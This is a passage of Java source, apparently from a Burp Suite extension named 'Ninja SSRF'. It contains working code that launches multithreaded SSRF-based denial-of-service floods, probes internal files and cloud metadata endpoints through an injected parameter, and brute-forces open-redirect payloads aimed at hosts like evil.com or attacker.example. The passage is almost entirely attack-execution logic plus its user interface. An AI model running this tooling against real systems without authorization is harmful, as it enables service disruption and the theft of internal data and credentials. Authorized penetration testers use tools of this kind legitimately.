                    }
                    finally {
                        inFlightGate.release();
                    }
                }
            });
        }

        // Monitor completion in a background thread and shutdown
        new Thread(() -> {
            try {
                dosExecutor.shutdown();
                dosExecutor.awaitTermination(Long.MAX_VALUE, TimeUnit.MILLISECONDS);
            } catch (InterruptedException ignored) {
            } finally {
                dosExecutor = null;
            }
        }, "Ninja-SSRF-DoS-Monitor").start();
    }

    private void openDosAttackDialog(String method, String url, String heavyUrl, int threads, int maxRequests) {
        if (dosAttackDialog == null) {
            java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
            dosAttackDialog = new JDialog(owner, "Ninja SSRF DoS Attack", Dialog.ModalityType.MODELESS);
            dosAttackDialog.setLayout(new BorderLayout(5, 5));

            JLabel headerLabel = new JLabel();
            headerLabel.setFont(headerLabel.getFont().deriveFont(Font.BOLD));
            JPanel header = new JPanel(new BorderLayout(5, 5));
            header.add(headerLabel, BorderLayout.CENTER);
            JButton stopBtn = new JButton("Stop");
            stopBtn.addActionListener(e -> stopDosAttackWorkers());
            JButton closeBtn = new JButton("Close");
            closeBtn.addActionListener(e -> {
                stopDosAttackWorkers();
                dosAttackDialog.setVisible(false);
            });
            JPanel controls = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
            controls.add(stopBtn);
            controls.add(closeBtn);
            header.add(controls, BorderLayout.EAST);
            dosAttackDialog.add(header, BorderLayout.NORTH);
            dosAttackDialog.setDefaultCloseOperation(WindowConstants.HIDE_ON_CLOSE);
            dosAttackDialog.addWindowListener(new WindowAdapter() {
                @Override
                public void windowClosing(WindowEvent e) {
                    stopDosAttackWorkers();
                }
            });

            dosAttackTableModel = new DosAttackTableModel();
            dosAttackTable = new JTable(dosAttackTableModel);
            dosAttackTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
            SortableTableHelper.install(dosAttackTable, 0, SortOrder.DESCENDING);
            dosAttackTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
            JPopupMenu dosMenu = new JPopupMenu();
            JMenuItem sendToRepeaterItem = new JMenuItem("Send selected to Repeater");
            sendToRepeaterItem.addActionListener(e -> sendSelectedDosAttackToRepeater());
            dosMenu.add(sendToRepeaterItem);
            dosAttackTable.setComponentPopupMenu(dosMenu);
            JScrollPane tableScroll = new JScrollPane(dosAttackTable);
            tableScroll.setBorder(BorderFactory.createTitledBorder("DoS requests"));

            dosAttackRequestArea = new JTextArea(10, 60);
            dosAttackRequestArea.setEditable(false);
            dosAttackRequestArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane reqScroll = new JScrollPane(dosAttackRequestArea);
            reqScroll.setBorder(BorderFactory.createTitledBorder("Request"));

            dosAttackResponseArea = new JTextArea(10, 60);
            dosAttackResponseArea.setEditable(false);
            dosAttackResponseArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane respScroll = new JScrollPane(dosAttackResponseArea);
            respScroll.setBorder(BorderFactory.createTitledBorder("Response"));

            JSplitPane detailSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, reqScroll, respScroll);
            detailSplit.setResizeWeight(0.5);

            JSplitPane mainSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT, tableScroll, detailSplit);
            mainSplit.setResizeWeight(0.4);

            dosAttackDialog.add(mainSplit, BorderLayout.CENTER);

            dosAttackTable.getSelectionModel().addListSelectionListener(e -> {
                if (!e.getValueIsAdjusting()) {
                    updateDosDetailFromSelection();
                }
            });

            dosAttackDialog.setSize(900, 600);
            dosAttackDialog.setResizable(true);
        }

        if (dosAttackTableModel != null) {
            dosAttackTableModel.clear();
        }
        if (dosAttackRequestArea != null) {
            dosAttackRequestArea.setText("");
        }
        if (dosAttackResponseArea != null) {
            dosAttackResponseArea.setText("");
        }

        String label = String.format("DoS target: [%s] %s  | heavy file: %s  | threads=%d, maxRequests=%d",
                method, url, heavyUrl, threads, maxRequests);
        ((JLabel)((JPanel)dosAttackDialog.getContentPane().getComponent(0)).getComponent(0)).setText(label);

        if (!dosAttackDialog.isVisible()) {
            dosAttackDialog.setLocationRelativeTo(SwingUtilities.getWindowAncestor(this));
            dosAttackDialog.setVisible(true);
        } else {
            dosAttackDialog.toFront();
        }
    }

    private void recordDosAttack(int index, int status, long elapsedMs, int length, String url,
                                 byte[] request, byte[] response) {
        if (dosAttackTableModel == null) return;
        dosAttackTableModel.addAttack(new DosAttackRow(SortKeys.next(), index, status, elapsedMs, length, url, request, response));
        if (dosAttackTable != null) {
            SortableTableHelper.refreshSort(dosAttackTable);
        }
    }

    private void updateDosDetailFromSelection() {
        if (dosAttackTable == null || dosAttackTableModel == null) return;
        int viewRow = dosAttackTable.getSelectedRow();
        if (viewRow < 0) return;
        int modelRow = dosAttackTable.convertRowIndexToModel(viewRow);
        DosAttackRow r = dosAttackTableModel.getRow(modelRow);
        if (r == null) return;

        if (dosAttackRequestArea != null) {
            if (r.request != null) {
                dosAttackRequestArea.setText(helpers.bytesToString(r.request));
            } else {
                dosAttackRequestArea.setText("");
            }
            dosAttackRequestArea.setCaretPosition(0);
        }
        if (dosAttackResponseArea != null) {
            if (r.response != null) {
                dosAttackResponseArea.setText(helpers.bytesToString(r.response));
            } else {
                dosAttackResponseArea.setText("");
            }
            dosAttackResponseArea.setCaretPosition(0);
        }
    }

    private void downloadAttackDebugLog() {
        JFileChooser fc = new JFileChooser();
        fc.setDialogTitle("Save attack debug log");
        fc.setSelectedFile(new File("attack-debug-log.txt"));
        int choice = fc.showSaveDialog(this);
        if (choice != JFileChooser.APPROVE_OPTION) {
            return;
        }
        File out = fc.getSelectedFile();
        if (out == null) {
            return;
        }
        StringBuilder sb = new StringBuilder(64 * 1024);
        sb.append("Ninja SSRF - Attack debug log\n");
        sb.append("targets: ").append(targets.size()).append('\n');
        sb.append("selectedTargetIndex: ").append(targetCombo != null ? targetCombo.getSelectedIndex() : -1).append('\n');
        sb.append("activeAttackMode: ").append(activeAttackMode).append('\n');
        sb.append('\n');

        sb.append("=== Parameters to attack ===\n");
        if (attackParamsModel != null) {
            for (int i = 0; i < attackParamsModel.getRowCount(); i++) {
                sb.append(i + 1).append(") ");
                sb.append("target=").append(String.valueOf(attackParamsModel.getValueAt(i, 1))).append(", ");
                sb.append("param=").append(String.valueOf(attackParamsModel.getValueAt(i, 2))).append(", ");
                sb.append("location=").append(String.valueOf(attackParamsModel.getValueAt(i, 3))).append(", ");
                sb.append("source=").append(String.valueOf(attackParamsModel.getValueAt(i, 4))).append('\n');
            }
        }
        sb.append('\n');

        sb.append("=== Internal/XSPA scan log ===\n");
        if (attackLogArea != null) {
            sb.append(attackLogArea.getText()).append('\n');
        }

        sb.append("=== DoS rows ===\n");
        if (dosAttackTableModel != null) {
            for (int i = 0; i < dosAttackTableModel.getRowCount(); i++) {
                DosAttackRow r = dosAttackTableModel.getRow(i);
                if (r == null) continue;
                sb.append(i + 1).append(") req#=").append(r.index)
                        .append(", status=").append(r.status)
                        .append(", ms=").append(r.elapsedMs)
                        .append(", len=").append(r.length)
                        .append(", payload=").append(r.url).append('\n');
                sb.append("-- DoS request --\n");
                sb.append(r.request != null ? helpers.bytesToString(r.request) : "<null>").append('\n');
                sb.append("-- DoS response --\n");
                sb.append(r.response != null ? helpers.bytesToString(r.response) : "<null>").append("\n\n");
            }
        }

        sb.append("=== File/metadata rows ===\n");
        if (fileAttackTableModel != null) {
            for (int i = 0; i < fileAttackTableModel.getRowCount(); i++) {
                FileAttackRow r = fileAttackTableModel.getRow(i);
                if (r == null) continue;
                sb.append(i + 1).append(") target=").append(r.target)
                        .append(", status=").append(r.status)
                        .append(", ms=").append(r.elapsedMs)
                        .append(", len=").append(r.length).append('\n');
                sb.append("-- File request --\n");
                sb.append(r.request != null ? helpers.bytesToString(r.request) : "<null>").append('\n');
                sb.append("-- File response --\n");
                sb.append(r.response != null ? helpers.bytesToString(r.response) : "<null>").append("\n\n");
            }
        }

        sb.append("=== Open redirect rows ===\n");
        if (openRedirectTableModel != null) {
            for (int i = 0; i < openRedirectTableModel.getRowCount(); i++) {
                RedirAttackRow r = openRedirectTableModel.getRow(i);
                if (r == null) continue;
                sb.append(i + 1).append(") req#=").append(r.index)
                        .append(", param=").append(r.paramLabel)
                        .append(", payload=").append(r.payloadShort)
                        .append(", match=").append(r.matchWhere)
                        .append(", status=").append(r.status)
                        .append(", ms=").append(r.elapsedMs)
                        .append(", len=").append(r.len).append('\n');
                sb.append("-- Redirect request --\n");
                sb.append(r.request != null ? helpers.bytesToString(r.request) : "<null>").append('\n');
                sb.append("-- Redirect response --\n");
                sb.append(r.response != null ? helpers.bytesToString(r.response) : "<null>").append("\n\n");
            }
        }

        try {
            Files.write(out.toPath(), sb.toString().getBytes(StandardCharsets.UTF_8));
            JOptionPane.showMessageDialog(this, "Saved attack log:\n" + out.getAbsolutePath(),
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
        } catch (Exception ex) {
            JOptionPane.showMessageDialog(this, "Could not save log: " + ex.getMessage(),
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
        }
    }

    private void sendSelectedDosAttackToRepeater() {
        if (dosAttackTable == null || dosAttackTableModel == null) return;
        int viewRow = dosAttackTable.getSelectedRow();
        if (viewRow < 0) return;
        int modelRow = dosAttackTable.convertRowIndexToModel(viewRow);
        DosAttackRow r = dosAttackTableModel.getRow(modelRow);
        if (r == null || r.request == null || dosAttackService == null) return;
        try {
            for (java.lang.reflect.Method m : callbacks.getClass().getMethods()) {
                if (!"sendToRepeater".equals(m.getName())) continue;
                Class<?>[] params = m.getParameterTypes();
                if (params.length == 5 && params[0] == String.class && params[1] == int.class
                        && params[2] == boolean.class && params[3] == byte[].class && params[4] == String.class) {
                    m.invoke(callbacks, dosAttackService.getHost(), dosAttackService.getPort(),
                            "https".equalsIgnoreCase(dosAttackService.getProtocol()), r.request, "DoS #" + r.index);
                    return;
                }
                if (params.length == 4 && params[0] == String.class && params[1] == int.class
                        && params[2] == boolean.class && params[3] == byte[].class) {
                    m.invoke(callbacks, dosAttackService.getHost(), dosAttackService.getPort(),
                            "https".equalsIgnoreCase(dosAttackService.getProtocol()), r.request);
                    return;
                }
            }
        } catch (Exception ignored) {
            // best-effort
        }
    }

    /**
     * Start the Internal file / metadata attack using the current configuration.
     */
    private void startFileAttack() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            JOptionPane.showMessageDialog(this,
                    "Select a target first in the Attacks tab.",
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        SSRFCandidate c = targets.get(idx);
        IHttpRequestResponse baseMsg = c.getMessageInfo();
        if (baseMsg == null || baseMsg.getRequest() == null) {
            JOptionPane.showMessageDialog(this,
                    "No base request available for this target.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }
        String paramName = c.getParamName();
        if (paramName == null || paramName.isEmpty()) {
            JOptionPane.showMessageDialog(this,
                    "No parameter name associated with this SSRF candidate; cannot inject.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }

        java.util.List<String> targetsToHit;
        if (fileTryAllCheck != null && fileTryAllCheck.isSelected()) {
            targetsToHit = new java.util.ArrayList<>();
            if (fileTargetsModel != null) {
                for (int i = 0; i < fileTargetsModel.size(); i++) {
                    targetsToHit.add(fileTargetsModel.getElementAt(i));
                }
            }
        } else {
            targetsToHit = fileTargetsList.getSelectedValuesList();
        }
        if (targetsToHit == null || targetsToHit.isEmpty()) {
            JOptionPane.showMessageDialog(this,
                    "Select at least one internal file or metadata target (or enable 'Try all targets').",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }

        int threads = FILE_METADATA_ATTACK_THREADS;
        int maxRequests = FILE_METADATA_ATTACK_MAX_REQUESTS;

        openFileAttackDialog(c.getMethod(), c.getUrl(), targetsToHit, threads, maxRequests);

        fileStopRequested = false;
        if (fileExecutor != null) {
            fileExecutor.shutdownNow();
        }
        fileExecutor = Executors.newFixedThreadPool(threads);

        byte[] baseReq = baseMsg.getRequest();
        java.util.concurrent.atomic.AtomicInteger counter = new java.util.concurrent.atomic.AtomicInteger(0);
        int targetCount = targetsToHit.size();

        for (int i = 0; i < threads; i++) {
            fileExecutor.submit(() -> {
                while (!fileStopRequested) {
                    int idxReq = counter.getAndIncrement();
                    if (idxReq >= maxRequests) {
                        break;
                    }
                    String target = targetsToHit.get(idxReq % targetCount);
                    String injected = applyBypassesToUrl(target);
                    try {
                        IParameter origParam = helpers.getRequestParameter(baseReq, paramName);
                        if (origParam == null) {
                            final String msgErr = "Could not find parameter '" + paramName + "' in base request for file/metadata attack.\n";
                            SwingUtilities.invokeLater(() -> {
                                if (fileAttackRequestArea != null) {
                                    fileAttackRequestArea.append(msgErr);
                                }
                            });
                            break;
                        }
                        byte[] fileReq = BurpParameterInjection.updateParameterValue(helpers, baseReq, origParam,
                                injected, origParam.getType() == IParameter.PARAM_URL);
                        if (fileReq == null) {
                            final String msgErr = "Could not inject into parameter '" + paramName + "' (unsupported type or bad offsets).\n";
                            SwingUtilities.invokeLater(() -> {
                                if (fileAttackRequestArea != null) {
                                    fileAttackRequestArea.append(msgErr);
                                }
                            });
                            break;
                        }

                        long startNs = System.nanoTime();
                        IHttpRequestResponse respMsg = callbacks.makeHttpRequest(baseMsg.getHttpService(), fileReq);
                        long elapsedMs = (System.nanoTime() - startNs) / 1_000_000L;

                        int statusCode = -1;
                        int bodyLen = 0;
                        byte[] respBytes = null;
                        if (respMsg != null && respMsg.getResponse() != null) {
                            respBytes = respMsg.getResponse();
                            try {
                                burp.IResponseInfo ri = helpers.analyzeResponse(respBytes);
                                statusCode = ri.getStatusCode();
                                int bodyOff = ri.getBodyOffset();
                                bodyLen = respBytes.length - bodyOff;
                            } catch (Exception ignored) {
                            }
                        }

                        final int fIndex = idxReq + 1;
                        final int fStatus = statusCode;
                        final long fElapsed = elapsedMs;
                        final int fLen = bodyLen;
                        final String fTarget = target;
                        final byte[] fReq = fileReq != null ? fileReq.clone() : null;
                        final byte[] fResp = respBytes != null ? respBytes.clone() : null;
                        SwingUtilities.invokeLater(() -> recordFileAttack(fIndex, fTarget, fStatus, fElapsed, fLen, fReq, fResp));
                    } catch (Exception ex) {
                        final String msgErr = ex.getMessage();
                        final int fIndex = idxReq + 1;
                        SwingUtilities.invokeLater(() -> {
                            if (fileAttackRequestArea != null) {
                                fileAttackRequestArea.append("Error on request #" + fIndex + ": " + msgErr + "\n");
                            }
                        });
                    }
                }
            });
        }

        new Thread(() -> {
            try {
                fileExecutor.shutdown();
                fileExecutor.awaitTermination(Long.MAX_VALUE, TimeUnit.MILLISECONDS);
            } catch (InterruptedException ignored) {
            } finally {
                fileExecutor = null;
            }
        }, "Ninja-SSRF-File-Metadata-Monitor").start();
    }

    private void openFileAttackDialog(String method, String url, java.util.List<String> targetsToHit,
                                      int threads, int maxRequests) {
        if (fileAttackDialog == null) {
            java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
            fileAttackDialog = new JDialog(owner, "Ninja SSRF Internal file / metadata attack", Dialog.ModalityType.MODELESS);
            fileAttackDialog.setLayout(new BorderLayout(5, 5));

            JLabel headerLabel = new JLabel();
            headerLabel.setFont(headerLabel.getFont().deriveFont(Font.BOLD));
            JPanel header = new JPanel(new BorderLayout(5, 5));
            header.add(headerLabel, BorderLayout.CENTER);
            JButton stopBtn = new JButton("Stop");
            stopBtn.addActionListener(e -> fileStopRequested = true);
            JButton closeBtn = new JButton("Close");
            closeBtn.addActionListener(e -> fileAttackDialog.setVisible(false));
            JPanel controls = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
            controls.add(stopBtn);
            controls.add(closeBtn);
            header.add(controls, BorderLayout.EAST);
            fileAttackDialog.add(header, BorderLayout.NORTH);

            fileAttackTableModel = new FileAttackTableModel();
            fileAttackTable = new JTable(fileAttackTableModel);
            fileAttackTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
            SortableTableHelper.install(fileAttackTable, 0, SortOrder.DESCENDING);
            fileAttackTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
            JScrollPane tableScroll = new JScrollPane(fileAttackTable);
            tableScroll.setBorder(BorderFactory.createTitledBorder("File/metadata requests"));

            fileAttackRequestArea = new JTextArea(10, 60);
            fileAttackRequestArea.setEditable(false);
            fileAttackRequestArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane reqScroll = new JScrollPane(fileAttackRequestArea);
            reqScroll.setBorder(BorderFactory.createTitledBorder("Request"));

            fileAttackResponseArea = new JTextArea(10, 60);
            fileAttackResponseArea.setEditable(false);
            fileAttackResponseArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane respScroll = new JScrollPane(fileAttackResponseArea);
            respScroll.setBorder(BorderFactory.createTitledBorder("Response"));

            JSplitPane detailSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, reqScroll, respScroll);
            detailSplit.setResizeWeight(0.5);

            JSplitPane mainSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT, tableScroll, detailSplit);
            mainSplit.setResizeWeight(0.4);

            fileAttackDialog.add(mainSplit, BorderLayout.CENTER);

            fileAttackTable.getSelectionModel().addListSelectionListener(e -> {
                if (!e.getValueIsAdjusting()) {
                    updateFileDetailFromSelection();
                }
            });

            fileAttackDialog.setSize(900, 600);
            fileAttackDialog.setResizable(true);
        }

        if (fileAttackTableModel != null) {
            fileAttackTableModel.clear();
        }
        if (fileAttackRequestArea != null) {
            fileAttackRequestArea.setText("");
        }
        if (fileAttackResponseArea != null) {
            fileAttackResponseArea.setText("");
        }

        String label = String.format("Internal file/metadata: [%s] %s  | %d threads, %d req cap, %d targets",
                method, url, threads, maxRequests, targetsToHit.size());
        ((JLabel)((JPanel)fileAttackDialog.getContentPane().getComponent(0)).getComponent(0)).setText(label);

        if (!fileAttackDialog.isVisible()) {
            fileAttackDialog.setLocationRelativeTo(SwingUtilities.getWindowAncestor(this));
            fileAttackDialog.setVisible(true);
        } else {
            fileAttackDialog.toFront();
        }
    }

    private void recordFileAttack(int index, String target, int status, long elapsedMs, int length,
                                  byte[] request, byte[] response) {
        if (fileAttackTableModel == null) return;
        fileAttackTableModel.addAttack(new FileAttackRow(SortKeys.next(), index, target, status, elapsedMs, length, request, response));
        if (fileAttackTable != null) {
            SortableTableHelper.refreshSort(fileAttackTable);
        }
    }

    private void updateFileDetailFromSelection() {
        if (fileAttackTable == null || fileAttackTableModel == null) return;
        int viewRow = fileAttackTable.getSelectedRow();
        if (viewRow < 0) return;
        int modelRow = fileAttackTable.convertRowIndexToModel(viewRow);
        FileAttackRow r = fileAttackTableModel.getRow(modelRow);
        if (r == null) return;

        if (fileAttackRequestArea != null) {
            if (r.request != null) {
                fileAttackRequestArea.setText(helpers.bytesToString(r.request));
            } else {
                fileAttackRequestArea.setText("");
            }
            fileAttackRequestArea.setCaretPosition(0);
        }
        if (fileAttackResponseArea != null) {
            if (r.response != null) {
                fileAttackResponseArea.setText(helpers.bytesToString(r.response));
            } else {
                fileAttackResponseArea.setText("");
            }
            fileAttackResponseArea.setCaretPosition(0);
        }
    }

    private static final class OpenRedirectJob {
        final AttackParam param;
        final String payload;

        OpenRedirectJob(AttackParam param, String payload) {
            this.param = param;
            this.payload = payload;
        }
    }

    private List<AttackParam> resolveOpenRedirectParams(SSRFCandidate c) {
        String key = keyFor(c);
        List<AttackParam> list = paramsByKey.get(key);
        if (list != null && !list.isEmpty()) {
            return new ArrayList<>(list);
        }
        int idx = targetCombo.getSelectedIndex();
        int tnum = (idx >= 0 && targetIndices != null && idx < targetIndices.length) ? targetIndices[idx] : 1;
        String pname = c.getParamName();
        if (pname == null || pname.isEmpty() || "(body)".equals(pname)) {
            return Collections.emptyList();
        }
        List<AttackParam> one = new ArrayList<>();
        one.add(new AttackParam(tnum, pname, detectionTypeToLocationLabel(c.getDetectionType()), "auto", SortKeys.next()));
        return one;
    }

    private static String detectionTypeToLocationLabel(SSRFCandidate.DetectionType t) {
        if (t == null) {
            return "Body";
        }
        switch (t) {
            case URL_PARAM:
                return "URL";
            case COOKIE:
                return "Cookie";
            case HEADER:
                return "Header";
            case BODY_PARAM:
            case BODY_SCHEME:
            default:
                return "Body";
        }
    }

    private IParameter findParameterForAttackParam(byte[] baseReq, IHttpRequestResponse msg, AttackParam ap) {
        IRequestInfo info = helpers.analyzeRequest(msg.getHttpService(), baseReq);
        List<IParameter> params = info.getParameters();
        if (params == null) {
            return null;
        }
        for (IParameter p : params) {
            if (!ap.name.equals(p.getName())) {
                continue;
            }
            if ("URL".equals(ap.location) && p.getType() == IParameter.PARAM_URL) {
                return p;
            }
            if ("Cookie".equals(ap.location) && p.getType() == IParameter.PARAM_COOKIE) {
                return p;
            }
            if (isBodyLikeAttackParamLocation(ap.location) && isBodyLikeBurpParameter(p.getType())) {
                return p;
            }
        }
        for (IParameter p : params) {
            if (ap.name.equals(p.getName())) {
                return p;
            }
        }
        return null;
    }

    private byte[] replaceHttpHeaderForOpenRedirect(byte[] baseReq, IHttpRequestResponse msg,
                                                    AttackParam ap, String newValue) {
        String headerName;
        if (ap.name != null && ap.name.indexOf(':') > 0) {
            headerName = ap.name.substring(0, ap.name.indexOf(':')).trim();
        } else {
            headerName = ap.name != null ? ap.name.trim() : "";
        }
        if (headerName.isEmpty()) {
            return null;
        }
        IRequestInfo info = helpers.analyzeRequest(msg.getHttpService(), baseReq);
        List<String> headers = info.getHeaders();
        String prefix = headerName + ":";
        String oldLine = null;
        if (headers != null) {
            for (int i = 1; i < headers.size(); i++) {
                String h = headers.get(i);
                if (h != null && h.regionMatches(true, 0, prefix, 0, prefix.length())) {
                    oldLine = h;
                    break;
                }
            }
        }
        if (oldLine == null) {
            return null;
        }
        String reqText = helpers.bytesToString(baseReq);
        String newLine = headerName + ": " + newValue;
        String replaced = reqText.replaceFirst(Pattern.quote(oldLine), Matcher.quoteReplacement(newLine));
        return helpers.stringToBytes(replaced);
    }

    private byte[] buildOpenRedirectRequest(byte[] baseReq, IHttpRequestResponse msg, AttackParam ap, String payload) {
        if ("Header".equals(ap.location)) {
            return replaceHttpHeaderForOpenRedirect(baseReq, msg, ap, payload);
        }
        IParameter orig = findParameterForAttackParam(baseReq, msg, ap);
        if (orig == null) {
            return null;
        }
        return BurpParameterInjection.updateParameterValue(helpers, baseReq, orig, payload,
                orig.getType() == IParameter.PARAM_URL);
    }

    private void startOpenRedirectAttack() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            JOptionPane.showMessageDialog(this,
                    "Select a target first in the Attacks tab.",
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        SSRFCandidate c = targets.get(idx);
        IHttpRequestResponse baseMsg = c.getMessageInfo();
        if (baseMsg == null || baseMsg.getRequest() == null) {
            JOptionPane.showMessageDialog(this,
                    "No base request available for this target.",
                    "Ninja SSRF", JOptionPane.WARNING_MESSAGE);
            return;
        }

        boolean customExhaustive = openRedirectCustomDomainRadio != null && openRedirectCustomDomainRadio.isSelected();
        OpenRedirectPayloads.ParsedCustomHttpUrl customParsed = null;
        String payloadHost;
        if (customExhaustive) {
            String customRaw = openRedirectCustomUrlField != null ? openRedirectCustomUrlField.getText() : "";
            customParsed = OpenRedirectPayloads.parseCustomHttpHttpsUrl(customRaw);
            if (customParsed == null || customParsed.hostWithOptionalPort.isEmpty()) {
                JOptionPane.showMessageDialog(openRedirectConfigDialog != null ? openRedirectConfigDialog : this,
                        "Custom mode requires a valid URL starting with http:// or https://, including a host "
                                + "(e.g. https://attacker.example/callback).",
                        "Open redirect", JOptionPane.WARNING_MESSAGE);
                return;
            }
            payloadHost = customParsed.hostWithOptionalPort;
        } else {
            payloadHost = OpenRedirectPayloads.normalizeHost(OpenRedirectPayloads.DEFAULT_OPEN_REDIRECT_URL);
            if (payloadHost.isEmpty()) {
                payloadHost = "evil.com";
            }
        }
        List<String> canaries = Collections.singletonList(payloadHost);

        List<AttackParam> paramSlots = resolveOpenRedirectParams(c);
        if (paramSlots.isEmpty()) {
            JOptionPane.showMessageDialog(openRedirectConfigDialog != null ? openRedirectConfigDialog : this,
                    "No parameters to inject. Add rows under \"Parameters to attack\" or use a candidate with a named parameter.",
                    "Open redirect", JOptionPane.WARNING_MESSAGE);
            return;
        }

        boolean extra = customExhaustive
                || (openRedirectExtraVariantsCheck == null || openRedirectExtraVariantsCheck.isSelected());
        List<String> rawPayloads = OpenRedirectPayloads.expand(payloadHost, extra);
        if (customExhaustive && customParsed != null) {
            rawPayloads = OpenRedirectPayloads.mergePayloadListsDedupe(
                    rawPayloads,
                    OpenRedirectPayloads.extraPayloadsFromAbsoluteUrl(customParsed.absoluteUrlTrimmed));
        }

        String bypassMode = openRedirectBypassCombo != null && openRedirectBypassCombo.getSelectedItem() != null
                ? openRedirectBypassCombo.getSelectedItem().toString()
                : OpenRedirectPayloads.BYPASS_NONE;

        List<OpenRedirectJob> jobs = new ArrayList<>();
        if (customExhaustive) {
            LinkedHashSet<String> jobDedupe = new LinkedHashSet<>();
            for (AttackParam ap : paramSlots) {
                for (String raw : rawPayloads) {
                    for (String mode : OpenRedirectPayloads.exhaustiveBypassModes()) {
                        String p = OpenRedirectPayloads.applyBypass(raw, mode, 0);
                        String key = ap.name + "\0" + ap.location + "\0" + p;
                        if (jobDedupe.add(key)) {
                            jobs.add(new OpenRedirectJob(ap, p));
                        }
                    }
                }
            }
        } else {
            int rot = 0;
            for (AttackParam ap : paramSlots) {
                for (String raw : rawPayloads) {
                    String p = OpenRedirectPayloads.applyBypass(raw, bypassMode, rot++);
                    jobs.add(new OpenRedirectJob(ap, p));
                }
            }
        }

        int maxReq = openRedirectMaxRequestsSpinner != null ? (Integer) openRedirectMaxRequestsSpinner.getValue() : 600;
        int totalGenerated = jobs.size();
        if (jobs.size() > maxReq) {
            jobs = new ArrayList<>(jobs.subList(0, maxReq));
            if (customExhaustive) {
                JOptionPane.showMessageDialog(openRedirectConfigDialog != null ? openRedirectConfigDialog : this,
                        "Exhaustive custom scan built " + totalGenerated + " unique probes; only the first " + maxReq
                                + " will run (Max requests cap). Increase the cap and start again for full coverage.",
                        "Open redirect", JOptionPane.INFORMATION_MESSAGE);
            }
        }

        int threads = openRedirectThreadsSpinner != null ? (Integer) openRedirectThreadsSpinner.getValue() : 12;

        String canarySummary = payloadHost;
        openOpenRedirectAttackDialog(c.getMethod(), c.getUrl(), canarySummary, jobs.size(), threads);

        openRedirectStopRequested = false;
        if (openRedirectExecutor != null) {
            openRedirectExecutor.shutdownNow();
        }
        openRedirectExecutor = Executors.newFixedThreadPool(threads);

        byte[] baseReq = baseMsg.getRequest();
        java.util.concurrent.atomic.AtomicInteger counter = new java.util.concurrent.atomic.AtomicInteger(0);
        final List<OpenRedirectJob> jobList = jobs;
        final List<String> canariesF = new ArrayList<>(canaries);

        for (int t = 0; t < threads; t++) {
            openRedirectExecutor.submit(() -> {
                while (!openRedirectStopRequested) {
                    int j = counter.getAndIncrement();
                    if (j >= jobList.size()) {
                        break;
                    }
                    OpenRedirectJob job = jobList.get(j);
                    try {
                        byte[] req = buildOpenRedirectRequest(baseReq, baseMsg, job.param, job.payload);
                        if (req == null) {
                            SwingUtilities.invokeLater(() -> {
                                if (openRedirectRequestArea != null) {
                                    openRedirectRequestArea.append("Skip: could not inject param " + job.param.name + "\n");
                                }
                            });
                            continue;
                        }
                        long startNs = System.nanoTime();
                        IHttpRequestResponse respMsg = callbacks.makeHttpRequest(baseMsg.getHttpService(), req);
                        long elapsedMs = (System.nanoTime() - startNs) / 1_000_000L;
                        int statusCode = -1;
                        int bodyLen = 0;
                        byte[] respBytes = null;
                        if (respMsg != null && respMsg.getResponse() != null) {
                            respBytes = respMsg.getResponse();
                            try {
                                burp.IResponseInfo ri = helpers.analyzeResponse(respBytes);
                                statusCode = ri.getStatusCode();
                                int bodyOff = ri.getBodyOffset();
                                bodyLen = respBytes.length - bodyOff;
                            } catch (Exception ignored) {
                                statusCode = parseHttpStatusLine(respBytes, helpers);
                                bodyLen = Math.max(0, respBytes.length);
                            }
                            if (statusCode < 0) {
                                statusCode = parseHttpStatusLine(respBytes, helpers);
                            }
                        }
                        OpenRedirectDetector.MatchKind mk = OpenRedirectDetector.detect(canariesF, req, respBytes, helpers);
                        final int fj = j + 1;
                        final int fStatus = statusCode;
                        final long fElapsed = elapsedMs;
                        final int fLen = bodyLen;
                        final String fMatch = OpenRedirectDetector.matchLabel(mk);
                        final String fParam = job.param.name + " [" + job.param.location + "]";
                        final String fPayloadShort = job.payload.length() > 80 ? job.payload.substring(0, 77) + "..." : job.payload;
                        final byte[] fReq = req.clone();
                        final byte[] fResp = respBytes != null ? respBytes.clone() : null;
                        SwingUtilities.invokeLater(() -> recordOpenRedirectRow(fj, fParam, fPayloadShort, fMatch, fStatus, fElapsed, fLen, fReq, fResp));
                    } catch (Exception ex) {
                        final String msgErr = ex.getMessage();
                        final int fj = j + 1;
                        SwingUtilities.invokeLater(() -> {
                            if (openRedirectRequestArea != null) {
                                openRedirectRequestArea.append("Error #" + fj + ": " + msgErr + "\n");
                            }
                        });
                    }
                }
            });
        }

        new Thread(() -> {
            try {
                openRedirectExecutor.shutdown();
                openRedirectExecutor.awaitTermination(Long.MAX_VALUE, TimeUnit.MILLISECONDS);
            } catch (InterruptedException ignored) {
            } finally {
                openRedirectExecutor = null;
            }
        }, "Ninja-SSRF-OpenRedirect-Monitor").start();
    }

    /**
     * Highlights {@code Match} cells when a possible open redirect was detected (green in brute-force table).
     */
    private void installOpenRedirectMatchColumnGreenRenderer() {
